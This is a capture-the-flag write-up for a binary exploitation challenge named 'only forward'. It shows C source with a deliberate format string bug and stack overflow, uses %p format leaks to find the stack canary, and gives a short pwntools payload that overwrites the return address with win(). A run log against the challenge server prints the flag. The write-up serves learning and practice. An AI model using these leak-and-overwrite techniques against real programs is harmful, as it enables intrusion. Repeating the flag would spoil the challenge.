# only forward md

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void setup(void) {
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
    setbuf(stderr, NULL);
}

void win(void) {
    FILE *fp = fopen("flag.txt", "r");
    char flag[128];

    if (!fp) {
        puts("flag.txt not found");
        exit(1);
    }

    if (fgets(flag, sizeof(flag), fp) == NULL) {
        puts("failed to read flag");
        fclose(fp);
        exit(1);
    }

    printf("Congratulations! %s\n", flag);
    fclose(fp);
    exit(0);
}

void vuln(void) {
    char name[64];
    char buf[64];

    puts("What's your name?");
    read(0, name, 64);

    puts("Hello!");
    printf(name);
    puts("");

    puts("Tell me something:");
    read(0, buf, 256);

    puts("Bye!");
}

int main(void) {
    setup();
    vuln();
    return 0;
}
```

okay so this is a simple format string vulnerability bug. how do we know this?

```
char name[64];
char buf[64];

puts("What's your name?");
read(0, name, 64);

puts("Hello!");
printf(name);
puts("");

puts("Tell me something:");
read(0, buf, 256);
```

puts is writing out what we put in, which means if we throw in a bit of formatting like %x %p here and there, it'll start replacing it, and hence we can leak addresses

since there's a win function involved it's basic ROP we need to pull off with this


```
(pwn-venv) [shaurya@omen-arch only forward]$ checksec only-forward/chal
[*] '/home/shaurya/Projects/shaurya_phase2/curated/binex/only forward/only-forward/chal'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
(pwn-venv) [shaurya@omen-arch only forward]$ 
```

no PIE, so we don't have to worry about anything

but there IS canary so first we try to leak the canary bytes, lowest byte is always 0x00

we can leak it through the name section by doing %p which starts to pull stuff off stack


![alt text](image.png)

```
%1$p = 0x7f252441a603
%2$p = 0x7f252441b750
%3$p = 0x7f252441b750
%4$p = (nil)
%5$p = (nil)
%6$p = 0x4141414141414141   ← our "AAAAAAAA" marker
```

no canary found yet so lets try even harder

after much trial and tribulation i found the canary to be at position 23

```
[+] Starting local process 'only-forward/chal': pid 538373
pos 23: 0xc1493b49d083b700
[*] Stopped process 'only-forward/chal' (pid 538373)
[+] Starting local process 'only-forward/chal': pid 538375
pos 23: 0xf34592cc420f900
[*] Stopped process 'only-forward/chal' (pid 538375)
[+] Starting local process 'only-forward/chal': pid 538377
pos 23: 0x621a35aa54863400
[*] Stopped process 'only-forward/chal' (pid 538377)
[+] Starting local process 'only-forward/chal': pid 538379
pos 23: 0xca9c101a9ba5cb00
[*] Stopped process 'only-forward/chal' (pid 538379)
[+] Starting local process 'only-forward/chal': pid 538382
pos 23: 0x62b04aa242a39200
[*] Stopped process 'only-forward/chal' (pid 538382)
```

canary's 0x00 byte doesn't change across processes so this is a good confirmation to know

now we use the leaked canary
![alt text](image-1.png)

```py
payload  = b'A' * 72  # 72 bytes as padding
payload += p64(canary) # canary to replace
payload += b'B' * 8 # alignment 
payload += p64(win_addr) # address
```

```
[+] Opening connection to 34.170.146.252 on port 26872: Done
[*] win() at 0x4012a4
[*] Canary: 0x28578c023e9fcd00
[*] Switching to interactive mode
Bye!
Congratulations! Alpaca{The_canary_still_sleeps_Well_done!}
[*] Got EOF while reading in interactive
$  
```